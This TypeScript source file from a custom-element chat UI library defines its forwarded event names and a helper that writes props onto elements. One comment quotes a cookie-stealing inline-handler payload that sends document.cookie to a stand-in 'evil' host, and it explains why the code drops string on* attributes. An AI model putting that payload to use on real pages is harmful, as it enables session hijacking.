import { isDefaultOn } from './default-on-attributes.js';

/**
 * Vanilla-DOM helpers shared by the framework wrappers' `AparteUi` pass-through
 * component. They live in core (zero-dep) so the four wrappers don't each carry
 * a byte-identical copy — only the framework-specific mounting differs.
 */

/**
 * Every custom event an aparté element dispatches on ITSELF — the set `AparteUi`
 * forwards through its single event output, in all four wrappers.
 *
 * `scripts/check-event-map.mjs` asserts this list against every non-`window` dispatch
 * in core.
 *
 * A PLUGIN's events are not here, `aparte-model-change` included. The reason is the
 * same one that keeps plugin tags out of the element registry: this default is core's,
 * and a third-party plugin's author cannot add to it, so listing ours would privilege
 * our packages over theirs. Pass the names you need — `events: ['aparte-model-change']`
 * — which is one line for everyone equally.
 *
 * Three events are deliberately NOT here for a different reason: `aparte-abort`,
 * `aparte-compact` and `aparte-config-change` go out through `window.dispatchEvent` —
 * they concern the whole page, not one subtree — so an element-level listener can never
 * receive them and listing them would promise a forward that cannot happen.
 *
 * The five lifecycle events (including `aparte-message-aborted`) ARE here:
 * `dispatchLifecycleEvent` dispatches them on the HOST ELEMENT, bubbling and composed
 * (`client/lifecycle-events.ts`), and the composer's `window` dispatch is a second,
 * page-wide broadcast, not the only one. The sentence above lists only what a `window`
 * dispatch is the sole path for.
 */
export const APARTE_DEFAULT_UI_EVENTS = [
    // <aparte-composer> and its parts
    'aparte-before-send',
    'aparte-send',
    'aparte-cancel',
    'aparte-composer-change',
    'aparte-composer-submit',
    'aparte-action-click',
    'aparte-attachment-preview',
    // <aparte-chat-bubble>
    'aparte-action',
    'aparte-retry',
    'aparte-continue',
    'aparte-edit',
    'aparte-feedback',
    'aparte-feedback-reason',
    'aparte-message-info',
    'aparte-branch-navigate',
    'aparte-link-click',
    // <aparte-chat-viewport>
    'aparte-segment-update',
    'aparte-reset-done',
    'aparte-path-changed',
    // <aparte-conversation-list>
    'aparte-conversation-select',
    'aparte-conversation-delete',
    'aparte-conversation-archive',
    'aparte-conversation-unarchive',
    'aparte-conversation-rename',
    'aparte-conversation-pin',
    'aparte-conversation-unpin',
    'aparte-conversation-move',
    // The conversation controller, on the chat host: a conversation's messages are on screen.
    'aparte-conversation-loaded',
    // the select primitives
    'aparte-select-change',
    'aparte-select-open',
    'aparte-select-close',
    'aparte-optgroup-toggle',
    // the shell and the transcript's own elements — the five the sweep found missing
    'aparte-suggestion',
    'aparte-context-threshold',
    'aparte-scroll-rail-jump',
    'aparte-sidebar-toggle',
    'aparte-split-resize',
    // <aparte-views>
    'aparte-views-change',
    'aparte-view-close',
    // <aparte-browser>
    'aparte-browser-navigate',
    'aparte-launcher-toggle',
    // the turn's lifecycle, dispatched on the HOST element by `dispatchLifecycleEvent`
    'aparte-message-start',
    'aparte-message-done',
    'aparte-message-error',
    'aparte-message-aborted',
    'aparte-message-paused',
    'aparte-message-resumed',
    'aparte-tool-approval-request',
    // an app's write outside a turn, said by the host element or the bare viewport
    'aparte-transcript-change',
] as const satisfies readonly string[];

/**
 * Every event name aparté dispatches ON an element, as a type.
 *
 * `as const` rather than `readonly string[]` because a TYPE needs the literals: the
 * Svelte wrapper derives its `on:` surface from `HTMLElementEventMap`, which
 * deliberately omits the five detail-less events (a map entry would type `e.detail` as
 * `null` and gain nothing). Because the wrapper declares the tags, which removes
 * `SvelteHTMLElements`' catch-all index signature, `on:aparte-cancel` — the stop
 * button — only type-checks if it is listed. This list knows those five, so it is the
 * source for "every event you can listen for".
 */
export type AparteUiEventName = typeof APARTE_DEFAULT_UI_EVENTS[number];

/** What `applyElementProps` last wrote on an element, by key: an attribute's string, or `null` for removed. */
const written = new WeakMap<HTMLElement, Map<string, string | null>>();

/**
 * Write `value` under `key` unless it is the value this function last wrote there, and remember it.
 * The comparison is with what was WRITTEN, not with what the element holds now: an element that
 * changes its own attribute (a select's `value`) keeps what it did until the prop next changes,
 * which is the rule the generated React components follow — a prop is a write, not a watch.
 */
function writeOnce(el: HTMLElement, key: string, value: string | null, write: () => void): void {
    let last = written.get(el);
    if (!last) written.set(el, (last = new Map()));
    if (last.has(key) && last.get(key) === value) return;
    last.set(key, value);
    write();
}

/** The keys of the last props bag applied to each element: a key that leaves it is cleared. */
const bags = new WeakMap<HTMLElement, Set<string>>();
/** The keys written to each element as PROPERTIES (an object, a function): cleared as `undefined`. */
const assignedProps = new WeakMap<Element, Set<string>>();

/** Properties given to an element not defined yet, kept for its setters. */
const pendingProps = new WeakMap<Element, Map<string, unknown>>();

/**
 * Assign a property, or keep it for the element's setter when it is not defined yet.
 *
 * A tag mounted before its definition upgrades once the definition arrives (a plugin loaded
 * lazily, a server render). A property assigned before then becomes the element's OWN property,
 * which shadows the setter the definition brings, for good: the element never saw it. Kept
 * aside, it is handed to the setter once the element is defined.
 */
function assignProperty(el: Element, key: string, value: unknown): void {
    let keys = assignedProps.get(el);
    if (!keys) assignedProps.set(el, (keys = new Set()));
    if (value === undefined) keys.delete(key);
    else keys.add(key);
    const tag = el.localName;
    const custom = tag.includes('-') && typeof customElements !== 'undefined';
    const definition = custom ? customElements.get(tag) : undefined;
    if (!custom || definition) {
        // Made before its tag was defined, and out of the page, it is not of its class yet.
        if (definition && !(el instanceof definition)) customElements.upgrade?.(el);
        // What waited for the definition is older than this.
        pendingProps.get(el)?.delete(key);
        (el as unknown as Record<string, unknown>)[key] = value;
        return;
    }
    let held = pendingProps.get(el);
    if (!held) {
        pendingProps.set(el, (held = new Map()));
        void customElements.whenDefined(tag).then(() => {
            const props = pendingProps.get(el);
            pendingProps.delete(el);
            if (!props) return;
            customElements.upgrade?.(el);
            for (const [k, v] of props) {
                delete (el as unknown as Record<string, unknown>)[k];
                (el as unknown as Record<string, unknown>)[k] = v;
            }
        });
    }
    held.set(key, value);
}

/**
 * Apply props to an aparté custom element. aparté elements are
 * **attribute-driven** (`observedAttributes`): assigning a property is either a
 * silent no-op (nothing observes it) or throws outright on a getter-only
 * accessor — `<aparte-composer>`'s `placeholder`/`disabled` are exactly that.
 * So primitives go through `setAttribute`; only values an attribute cannot carry
 * (objects, functions) are handed over as properties. Keys starting with `--`
 * become CSS variables; `on…` function values are ignored (event forwarding is
 * the wrapper's job).
 *
 * `transformValue` is applied to object/function values before they're set as
 * properties — Vue passes `toRaw` to unwrap its reactive proxy (a deep proxy
 * breaks Maps/class internals on a plain custom element); it defaults to identity.
 *
 * A wrapper calls this with the whole bag whenever the bag changes, so an attribute or a CSS
 * variable is written only when its value differs from the one this function last wrote on that
 * element: re-writing the same string still runs `attributeChangedCallback`. An object or a
 * function is assigned every time, even the same one, because it may have been mutated in place;
 * the element's setter keeps its state when it is handed what it already holds.
 */
export function applyElementProps(
    el: HTMLElement,
    props: Record<string, unknown>,
    transformValue: (value: unknown) => unknown = (value) => value,
    /**
     * `replace`: `props` is the element's WHOLE set of props (an `<AparteUi>` bag), so a key the
     * last such bag had and this one does not is cleared, as if it were given `undefined`.
     * `{ ...(fetching && { loading: true }) }` drops `loading` once fetching ends, and only the
     * keys present were written: the attribute stayed, and the skeleton rows with it. Without it,
     * `props` holds only what changed (a generated component), and an absent key is left alone.
     */
    options: { replace?: boolean } = {},
): void {
    const previous = options.replace ? bags.get(el) : undefined;
    if (options.replace) bags.set(el, new Set(Object.keys(props)));
    if (previous) {
        for (const key of previous) {
            if (key in props) continue;
            if (assignedProps.get(el)?.has(key)) assignProperty(el, key, undefined);
            else applyOne(el, key, undefined, transformValue);
        }
    }
    for (const [key, value] of Object.entries(props)) applyOne(el, key, value, transformValue);
}

/** One key of a props bag, written on `el` (see `applyElementProps`). */
function applyOne(el: HTMLElement, key: string, value: unknown, transformValue: (value: unknown) => unknown): void {
    {
        if (key.startsWith('--')) {
            /*
             * `null` / `undefined` REMOVE the property; they are not stringified.
             *
             * `props={{ '--aparte-select-bg': theme.selectBg }}` with the field undefined
             * would set the custom property to the token `undefined`. That is strictly worse
             * than not setting it: because the property would be SET, every
             * `var(--aparte-select-bg, <default>)` in core's stylesheet skips its
             * fallback and becomes invalid at computed-value time, so the declaration is
             * dropped entirely and the control renders unstyled rather than with the
             * theme default. An object came out as `[object Object]` the same way.
             *
             * Every other branch of this function removes on null/undefined/false too, and
             * consumers spread arbitrary prop bags in here.
             */
            if (value === null || value === undefined) writeOnce(el, key, null, () => el.style.removeProperty(key));
            else if (typeof value === 'object' || typeof value === 'function') writeOnce(el, key, null, () => el.style.removeProperty(key));
            else writeOnce(el, key, String(value), () => el.style.setProperty(key, String(value)));
        } else if (key.toLowerCase().startsWith('on')) {
            // `toLowerCase()` and not `startsWith('on')`, because an attribute NAME is
            // case-insensitive: `setAttribute('ONCLICK', …)` writes the same `onclick`
            // this branch refuses, so the lowercase-only guard was no guard at all
            // against a key spelled `ONCLICK` or `Onmouseover`. Same idiom as
            // `config/sanitize.ts`. Scoped to this branch on purpose — the `--` branch
            // above must keep the original key, since a CSS custom property IS
            // case-sensitive and `--aparteFoo` is not `--apartefoo`.
            //
            // Event handlers belong on the wrapper's event forwarding, not here —
            // and this drops them WHATEVER their type.
            //
            // No `typeof value === 'function'` condition: that would let a
            // STRING through to `setAttribute` at the bottom of this chain, and
            // `{ onclick: 'fetch("//evil/?"+document.cookie)' }` would become a live
            // inline handler. Consumers spread arbitrary prop bags into
            // `<AparteUi>` (React and Angular both), so those keys are not
            // necessarily authored by the app.
            //
            // Ignoring a string costs a consumer nothing, because an `on*` string is
            // not a working way to attach a listener here.
            el.removeAttribute(key);
        } else if (value === false && isDefaultOn(el, key)) {
            // ON by default (`<aparte-launcher>`'s `header`, the composer's `submit-on-enter`):
            // the element reads an absent attribute as ON, so removing it would turn it on.
            writeOnce(el, key, 'false', () => el.setAttribute(key, 'false'));
        } else if (value === null || value === undefined || value === false) {
            writeOnce(el, key, null, () => el.removeAttribute(key));
            // A key given an object or a function before is a property: cleared as one. Removing
            // the attribute alone left the element drawing with the old array or function. `false`
            // (`moveTargets: canMove && groups`) clears it too, as no value: a property that
            // wants an array or a function is never handed a boolean.
            if (assignedProps.get(el)?.has(key)) assignProperty(el, key, value === false ? undefined : value);
        } else if (typeof value === 'number' && Number.isNaN(value)) {
            /*
             * `NaN` removes the attribute rather than writing the string "NaN".
             *
             * Angular's `numberAttribute` returns `NaN` for undefined, null, '' and any
             * non-numeric expression, so `[scrollThreshold]="cfg.threshold"` with the
             * field unset wrote `scroll-threshold="NaN"`. Core's own fallbacks could not
             * recover: `parseInt('NaN' || '50', 10)` is NaN because `'NaN'` is truthy, so
             * `_isAtBottom()` (`… <= NaN`) stayed false forever — the transcript stopped
             * following a streaming reply and the scroll-to-bottom button never hid.
             * `<aparte-progress-spinner [value]="pct">` with `pct` unset became a
             * determinate ring frozen at 0% where the docblock promises the spinner.
             *
             * Removing it puts the element back on the default it documents, which is
             * what the binding meant. Nothing in the type system can catch this: the
             * generated directive emits `ngAcceptInputType_*: unknown`.
             */
            writeOnce(el, key, null, () => el.removeAttribute(key));
        } else if (value === true) {
            writeOnce(el, key, '', () => el.setAttribute(key, ''));
        } else if (typeof value === 'object' || typeof value === 'function') {
            // Always, even the same object or function: it may have been mutated in place (a Vue
            // `push` behind a deep watch, a Svelte 5 proxy, Svelte 4's `arr = arr`), and the element
            // keeps what the person was doing in it when given its own value again.
            assignProperty(el, key, transformValue(value));
        } else {
            writeOnce(el, key, String(value), () => el.setAttribute(key, String(value)));
        }
    }
}
